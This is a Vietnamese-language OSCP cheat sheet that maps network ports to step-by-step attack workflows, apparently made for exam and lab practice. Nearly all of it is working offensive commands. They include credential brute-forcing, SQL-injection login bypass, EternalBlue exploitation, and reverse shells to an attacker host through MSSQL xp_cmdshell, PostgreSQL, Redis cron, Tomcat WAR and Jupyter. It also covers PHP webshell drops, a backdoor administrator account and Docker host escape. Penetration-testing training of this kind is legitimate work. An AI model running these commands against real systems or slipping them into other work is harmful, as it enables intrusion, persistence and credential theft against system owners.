# OSCP — Port → Dịch Vụ → Workflow Chi Tiết

> Thấy port → xác định service → chạy đúng tool → follow the chain.

---

## Port 21 — FTP

```bash
# Bước 1: thử anonymous login
ftp IP
> anonymous
> (blank)                    # enter không nhập gì
> ls -la                     # liệt kê file, chú ý file ẩn
> cd <thư mục>
> get <file>                 # download
> binary                     # QUAN TRỌNG: set trước khi transfer binary/PHP!
> put shell.php               # thử upload → nếu OK = có write permission!

# Bước 2: mirror toàn bộ
wget -m ftp://anonymous:anonymous@IP

# Bước 3: nếu tìm thấy credentials → thử SSH/Web login

# Bước 4: nếu FTP write vào webroot → upload PHP shell
#   → trigger: http://IP/shell.php?cmd=id

# Brute force nếu không anonymous
hydra -L users.txt -P rockyou.txt IP ftp -t 4

# vsftpd 2.3.4 backdoor (port 6200)
searchsploit vsftpd 2.3.4
# payload: USER user:) → kết nối port 6200 để có shell
```

---

## Port 22 — SSH

```bash
# Bước 1: thử creds tìm được ở chỗ khác
ssh user@IP
ssh user@IP -p 2222          # port lạ

# Bước 2: thử private key
chmod 600 id_rsa
ssh -i id_rsa user@IP

# Bước 3: check version → tìm CVE
nmap -sV -p 22 IP
# OpenSSH < 7.7 → username enumeration (CVE-2018-15473)
searchsploit openssh 7.6

# Bước 4: brute force (last resort)
hydra -L users.txt -P rockyou.txt IP ssh -t 4

# Bước 5: sau khi vào → SSH tunneling
ssh -L 8080:127.0.0.1:8080 user@IP   # local port forward
ssh -D 1080 user@IP                   # SOCKS5 dynamic tunnel

# Key setup (tạo và cài key)
ssh-keygen -t rsa -b 4096 -f /tmp/mykey
echo "$(cat /tmp/mykey.pub)" >> ~/.ssh/authorized_keys
```

---

## Port 25 / 587 — SMTP

```bash
# Bước 1: banner grab + enum users
nc IP 25
EHLO test
VRFY root          # kiểm tra user tồn tại
VRFY admin
EXPN admins        # expand mailing list

# Script enum users
smtp-user-enum -M VRFY -U /usr/share/seclists/Usernames/top-usernames-shortlist.txt -t IP

# Bước 2: open relay test
swaks --to victim@domain --from attacker@domain --server IP

# Bước 3: kết hợp POP3 (port 110) để đọc email
```

---

## Port 53 — DNS

```bash
# Bước 1: zone transfer → rất hay ra hostname nội bộ!
dig axfr @IP domain.local
host -l domain.local IP
dnsrecon -d domain.local -t axfr -n IP

# Bước 2: reverse lookup
dnsrecon -r 192.168.1.0/24 -n IP

# Bước 3: brute subdomain
gobuster dns -d domain.local -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -r IP

# Bước 4: thêm vào /etc/hosts
echo "IP hostname.domain.local" >> /etc/hosts
```

---

## Port 80 / 443 — HTTP/HTTPS

```bash
# Bước 1: fingerprint
whatweb http://IP
curl -sI http://IP           # headers: Server, X-Powered-By, Set-Cookie
curl http://IP/robots.txt
curl http://IP/sitemap.xml
# view-source → tìm comment, JS file, hidden input, path

# Bước 2: gobuster
gobuster dir -u http://IP \
  -w /usr/share/seclists/Discovery/Web-Content/raft-small-directories.txt \
  -x php,html,txt,bak,old,zip -t 40

# Bước 3: nếu thấy login page
#   → SQLi bypass: admin'-- hoặc ' OR '1'='1'-- -
#   → Default creds: admin/admin, admin/password, admin/admin123

# Bước 4: nếu thấy file upload
#   → shell.php → chặn → shell.phtml → shell.php5 → shell.phar
#   → Burp: đổi Content-Type: image/jpeg nhưng giữ .php

# Bước 5: nếu thấy ?page= ?file= ?include= ?template=
#   → LFI: ?page=../../../../etc/passwd

# Bước 6: backup files thường bị quên
for f in index config login admin db wp-config; do
  for ext in .bak .old ~ .php.bak .php.old; do
    code=$(curl -s -o /dev/null -w "%{http_code}" http://IP/${f}${ext})
    [ "$code" != "404" ] && echo "FOUND [$code]: http://IP/${f}${ext}"
  done
done

# HTTPS: thêm -k
gobuster dir -k -u https://IP -w wordlist.txt
# Xem cert → tìm CN/SAN có thể là hostname
openssl s_client -connect IP:443 2>/dev/null | openssl x509 -noout -text | grep -A5 "Subject:"
```

---

## Port 110 / 995 — POP3

```bash
# Bước 1: connect
telnet IP 110

USER admin          # thử username từ SMTP/OSINT
PASS password       # thử password
PASS admin
PASS (blank)

# Bước 2: đọc email
LIST                # liệt kê emails
RETR 1              # đọc email 1
RETR 2
# → tìm: credentials, hints, nội dung quan trọng
QUIT

# POP3S (995)
openssl s_client -connect IP:995 -crlf

# Thử nhiều accounts (brute)
hydra -L users.txt -P passwords.txt IP pop3
```

---

## Port 139 / 445 — SMB

```bash
# Bước 1: list shares
smbclient -L //IP -N             # anonymous
smbclient -L //IP -U user%pass   # với credentials

# Bước 2: vào share → download tất cả
smbclient //IP/public -N
smb> ls
smb> mask ""
smb> recurse ON
smb> prompt OFF
smb> mget *
smb> exit

# Bước 3: đọc file tìm creds
grep -ri "pass\|password\|cred\|key\|secret\|admin" . 2>/dev/null
strings *.pdf *.docx *.xlsx *.zip 2>/dev/null
# Word/Excel: unzip file.docx -d docx_out && grep -r "pass" docx_out/

# Bước 4: smbmap xem permissions
smbmap -H IP
smbmap -H IP -u user -p pass
# READ ONLY → chỉ đọc; READ, WRITE → upload được!

# Bước 5: thử upload webshell (nếu share là webroot)
smb> put shell.php
# → trigger: http://IP/shell.php?cmd=id

# Bước 6: enum users, groups, password policy
netexec smb IP --users
netexec smb IP --groups
netexec smb IP --pass-pol
enum4linux -a IP

# Bước 7: EternalBlue check
nmap --script smb-vuln-ms17-010 -p 445 IP
# VULNERABLE:
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS IP; set LHOST tun0; run

# Bước 8: credential reuse
netexec smb 192.168.1.0/24 -u user -p pass --continue-on-success
# [+] (Pwn3d!) = admin access
```

---

## Port 389 / 636 — LDAP

```bash
# Bước 1: anonymous query
ldapsearch -x -H ldap://IP -b "dc=corp,dc=local"
ldapsearch -x -H ldap://IP -b "" -s base   # namingContexts

# Bước 2: với credentials
ldapsearch -x -H ldap://IP -b "dc=corp,dc=local" \
  -D "user@corp.local" -w "password" "(objectClass=user)" \
  cn sAMAccountName mail description

# Bước 3: tìm field description chứa password!
ldapsearch -x -H ldap://IP -b "dc=corp,dc=local" "(description=*)" description sAMAccountName

# Bước 4: list computers
ldapsearch -x -H ldap://IP -b "dc=corp,dc=local" "(objectClass=computer)" cn

# Bước 5: windapsearch (nhanh hơn)
windapsearch -d corp.local --dc IP -u "" --users
windapsearch -d corp.local --dc IP -u "" --computers
windapsearch -d corp.local --dc IP -u "" --privileged-users
```

---

## Port 1433 — MSSQL

```bash
# Bước 1: connect
impacket-mssqlclient sa:pass@IP              # SQL auth
impacket-mssqlclient DOMAIN/user:pass@IP -windows-auth
# Default creds thử: sa/(blank), sa/sa, sa/Sa@12345, sa/password

# Bước 2: enum
SQL> SELECT name FROM sys.databases;
SQL> USE master; SELECT name FROM sys.tables;
SQL> SELECT name, password_hash FROM sys.sql_logins;

# Bước 3: enable xp_cmdshell → RCE
SQL> EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
SQL> EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
SQL> EXEC xp_cmdshell 'whoami';

# Bước 4: download và execute payload
SQL> EXEC xp_cmdshell 'certutil -urlcache -split -f http://KALI/nc.exe C:\temp\nc.exe';
SQL> EXEC xp_cmdshell 'C:\temp\nc.exe KALI 4444 -e cmd.exe';

# Bước 5: linked servers (lateral movement)
SQL> SELECT name FROM sys.servers;
SQL> EXEC ('xp_cmdshell ''whoami''') AT [LINKED_SERVER];
```

---

## Port 2049 — NFS

```bash
# Bước 1: xem shares
showmount -e IP
# → /home/user (everyone) hoặc /data (*)

# Bước 2: xem config (khi đã vào shell)
cat /etc/exports
# → /share *(rw,no_root_squash)  ← DẤU HIỆU QUAN TRỌNG!

# Bước 3: mount từ Kali
mkdir /tmp/nfsmount
mount -t nfs IP:/share /tmp/nfsmount

# Bước 4a: no_root_squash → ghi SSH key với root Kali
mkdir -p /tmp/nfsmount/.ssh
cp ~/.ssh/id_rsa.pub /tmp/nfsmount/.ssh/authorized_keys
chmod 700 /tmp/nfsmount/.ssh
chmod 600 /tmp/nfsmount/.ssh/authorized_keys
ssh -i ~/.ssh/id_rsa user@IP

# Bước 4b: SUID bash
cp /bin/bash /tmp/nfsmount/bash && chmod +s /tmp/nfsmount/bash
# Target: /path/to/bash -p → root!

# Cleanup
umount /tmp/nfsmount
```

---

## Port 3306 — MySQL

```bash
# Bước 1: connect
mysql -h IP -u root              # thử không có password
mysql -h IP -u root -proot       # thử pass = root
mysql -h IP -u root -p           # nhập password

# Bước 2: enum
mysql> SHOW DATABASES;
mysql> USE wordpress;
mysql> SHOW TABLES;
mysql> SELECT * FROM wp_users;    # thường có password hash!
mysql> SELECT user, password FROM mysql.user;

# Bước 3: crack hash
# Hash dạng $P$ → hashcat -m 400 (WordPress)
# Hash dạng *ABC → hashcat -m 300 (MySQL)

# Bước 4: đọc/ghi file
mysql> SELECT LOAD_FILE('/etc/passwd');
mysql> SELECT LOAD_FILE('/var/www/html/config.php');   # DB creds!
mysql> SELECT '<?php system($_GET["c"]); ?>' INTO OUTFILE '/var/www/html/sh.php';
# → trigger: http://IP/sh.php?c=id
```

---

## Port 3389 — RDP

```bash
# Bước 1: thử creds
xfreerdp /u:Administrator /p:Password123 /v:IP /cert-ignore
xfreerdp /u:DOMAIN\\user /p:pass /v:IP /cert-ignore

# Bước 2: Pass-the-Hash
xfreerdp /u:Administrator /pth:NTLM_HASH /v:IP /cert-ignore /d:.
# Note: cần Restricted Admin Mode enabled

# Bước 3: brute force
hydra -L users.txt -P passwords.txt IP rdp -t 4

# Bước 4: sau khi có shell → enable RDP + add backdoor user
net user backdoor P@ssw0rd /add
net localgroup administrators backdoor /add
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="remote desktop" new enable=Yes
```

---

## Port 5432 — PostgreSQL

```bash
# Bước 1: connect
psql -h IP -U postgres
psql -h IP -U postgres -p pass

# Bước 2: enum
postgres=# \l                   # list databases
postgres=# \c database_name
postgres=# \dt                  # list tables
postgres=# SELECT * FROM users;

# Bước 3: RCE (superuser)
postgres=# COPY cmd_output FROM PROGRAM 'id';          # Postgres 9.3+
postgres=# CREATE TABLE tmp(output text);
postgres=# COPY tmp FROM PROGRAM 'bash -c "bash -i >& /dev/tcp/KALI/4444 0>&1"';

# Bước 4: đọc file
postgres=# CREATE TABLE tmp2(data text);
postgres=# COPY tmp2 FROM '/etc/passwd';
postgres=# SELECT * FROM tmp2;

# Check superuser
postgres=# SELECT rolsuper FROM pg_roles WHERE rolname=current_user;
```

---

## Port 5985 / 5986 — WinRM

```bash
# Bước 1: test trước
netexec winrm IP -u user -p pass
# [+] (Pwn3d!) = admin → shell

# Bước 2: connect
evil-winrm -i IP -u Administrator -p Password123
evil-winrm -i IP -u Administrator -H NTLM_HASH

# Bước 3: sau khi vào
*Evil-WinRM* PS> whoami /priv
*Evil-WinRM* PS> upload /path/to/winpeas.exe
*Evil-WinRM* PS> .\winpeas.exe
*Evil-WinRM* PS> download C:\Users\Administrator\Desktop\flag.txt
```

---

## Port 6379 — Redis

```bash
# Bước 1: test
redis-cli -h IP ping    # PONG = no auth
redis-cli -h IP         # nếu có auth: AUTH password

# Bước 2: enum data
redis-cli -h IP keys '*'
redis-cli -h IP get <keyname>
redis-cli -h IP config get *

# Bước 3: RCE via SSH keys (cần chạy với root)
redis-cli -h IP config set dir /root/.ssh/
redis-cli -h IP config set dbfilename authorized_keys
redis-cli -h IP set pwn "\n\nSS_PUBKEY_HERE\n\n"
redis-cli -h IP save
ssh -i ~/.ssh/id_rsa root@IP

# Bước 4: RCE via Cron
redis-cli -h IP config set dir /var/spool/cron/crontabs/
redis-cli -h IP config set dbfilename root
redis-cli -h IP set x "\n\n* * * * * bash -i >& /dev/tcp/KALI/4444 0>&1\n\n"
redis-cli -h IP save

# Bước 5: RCE via Webshell
redis-cli -h IP config set dir /var/www/html/
redis-cli -h IP config set dbfilename shell.php
redis-cli -h IP set x "<?php system(\$_GET['cmd']); ?>"
redis-cli -h IP save
curl http://IP/shell.php?cmd=id
```

---

## Port 8080 / 8443 — Tomcat / JBoss / Jetty

```bash
# Bước 1: identify
curl -sI http://IP:8080/
# Server: Apache-Coyote/1.1 → Tomcat
# Server: Jetty → Jetty

# Bước 2: Tomcat Manager
curl http://IP:8080/manager/html   # → 401 = có Manager!
# Default creds:
# tomcat:tomcat | admin:admin | tomcat:s3cr3t | manager:manager

# Bước 3: Deploy WAR shell
msfvenom -p java/jsp_shell_reverse_tcp LHOST=KALI LPORT=4444 -f war -o shell.war
nc -lvnp 4444
# Upload WAR → Deploy → trigger: http://IP:8080/shell/

# Metasploit
use exploit/multi/http/tomcat_mgr_upload
set HttpUsername tomcat; set HttpPassword tomcat; run

# Bước 4: Ghostcat AJP (port 8009)
nmap -p 8009 IP
# CVE-2020-1938: đọc file bên trong webapp
python ajpShooter.py http://IP:8080 8009 /WEB-INF/web.xml read
```

---

## Port 8888 — Jupyter Notebook

```bash
# Bước 1: access (thường không cần auth)
curl http://IP:8888

# Bước 2: RCE qua Terminal
# Browser: http://IP:8888 → New → Terminal
bash -i >& /dev/tcp/KALI/4444 0>&1

# Hoặc qua Python notebook:
# import subprocess; subprocess.run(['bash','-c','bash -i >& /dev/tcp/KALI/4444 0>&1'])
```

---

## Port 9200 — Elasticsearch

```bash
curl http://IP:9200/                           # version info
curl http://IP:9200/_cat/indices?v             # list indices
curl http://IP:9200/INDEX/_search?pretty&size=100  # dump data

# Tìm creds
curl "http://IP:9200/_all/_search?q=password&pretty"
curl "http://IP:9200/_all/_search?q=username&pretty"
```

---

## Port 27017 — MongoDB

```bash
mongosh "mongodb://IP:27017"   # thử không auth
# hoặc: mongo IP:27017

> show dbs
> use admin
> show collections
> db.users.find()
> db.getUsers()
> db.users.find({},{username:1,password:1})
```

---

## Port 161/UDP — SNMP

```bash
# QUAN TRỌNG: UDP!
sudo nmap -sU -p 161 IP

# Brute community string
onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp.txt IP

# Enum với community string "public"
snmpwalk -v2c -c public IP
snmpwalk -v2c -c public IP 1.3.6.1.4.1.77.1.2.25  # Windows users
snmpwalk -v2c -c public IP 1.3.6.1.2.1.25.4.2.1.2 # running processes

# snmp-check (tổng hợp)
snmp-check IP -c public
```

---

## Port 2375 — Docker API (exposed)

```bash
curl http://IP:2375/version
curl http://IP:2375/containers/json

# Escape container → host root
docker -H IP:2375 run -it -v /:/mnt alpine chroot /mnt sh
# → host filesystem ở /mnt → thực tế là root trên host!
```

---

## 🗂️ TỔNG HỢP NHANH

| Port | Service | Tool đầu tiên | Dấu hiệu nguy hiểm |
|------|---------|---------------|-------------------|
| 21 | FTP | `ftp IP` → anonymous | Write to webroot |
| 22 | SSH | `ssh -i key user@IP` | Reuse creds |
| 25 | SMTP | `nc IP 25` + VRFY | Open relay, user enum |
| 53 | DNS | `dig axfr @IP domain` | Zone transfer thành công |
| 80/443 | HTTP | `gobuster` + `whatweb` | Upload, LFI, login bypass |
| 110 | POP3 | `telnet IP 110` | Email có creds |
| 139/445 | SMB | `smbclient -L //IP -N` | Write share, no-auth |
| 389 | LDAP | `ldapsearch -x` | Description field có pass |
| 1433 | MSSQL | `impacket-mssqlclient` | xp_cmdshell, sa no-pass |
| 2049 | NFS | `showmount -e IP` | no_root_squash |
| 3306 | MySQL | `mysql -h IP -u root` | INTO OUTFILE vào webroot |
| 3389 | RDP | `xfreerdp /pth:HASH` | Pass-the-Hash |
| 5432 | PostgreSQL | `psql -h IP -U postgres` | COPY FROM PROGRAM = RCE |
| 5985 | WinRM | `evil-winrm -i IP` | Admin hash/pass = shell |
| 6379 | Redis | `redis-cli -h IP` | No-auth + chạy root |
| 8080 | Tomcat | `curl /manager/html` | Default creds → WAR |
| 8888 | Jupyter | `curl http://IP:8888` | No-auth = RCE |
| 9200 | Elasticsearch | `curl http://IP:9200` | No-auth = dump data |
| 27017 | MongoDB | `mongosh IP` | No-auth = dump all |
| 161/udp | SNMP | `onesixtyone IP` | Community=public |
| 2375 | Docker API | `curl http://IP:2375` | Exposed = host root |

---

## 🔎 SAU KHI VÀO ĐƯỢC SHELL — RECON TIẾP NGAY

```bash
# ─── LINUX ───
id; whoami; hostname; uname -a
ip a; ip route; arp -a         # card mạng mới → subnet mới!
cat /etc/hosts
ss -tlnp                        # local services ẩn trên 127.0.0.1
ps aux --no-header | grep -v '\[' | grep -v grep
env | grep -i "pass\|key\|token\|secret\|db\|api"
cat ~/.bash_history
find / -name "*.conf" -o -name "config.php" -o -name ".env" -o -name "id_rsa" 2>/dev/null | grep -v proc | head -30
cat /etc/crontab; ls /etc/cron*

# ─── WINDOWS ───
whoami /priv /groups
systeminfo | findstr /B /C:"OS" /C:"Domain"
ipconfig /all                   # adapter thứ 2 → subnet mới!
netstat -ano
net users
net localgroup administrators
cmdkey /list                    # saved credentials!
dir /s /b C:\*pass* C:\*cred* C:\*.config 2>nul
Get-ChildItem -Recurse C:\inetpub -Include web.config -ErrorAction SilentlyContinue
reg query HKCU\Software\SimonTatham\PuTTY\Sessions /s  # PuTTY saved sessions+creds

# ─── DẤU HIỆU CÓ SUBNET MỚI → đặt Chisel/Ligolo pivot ngay! ───
# Linux: ip a → thấy eth1, ens4 có IP subnet khác
# Windows: ipconfig /all → thấy adapter thứ 2
```
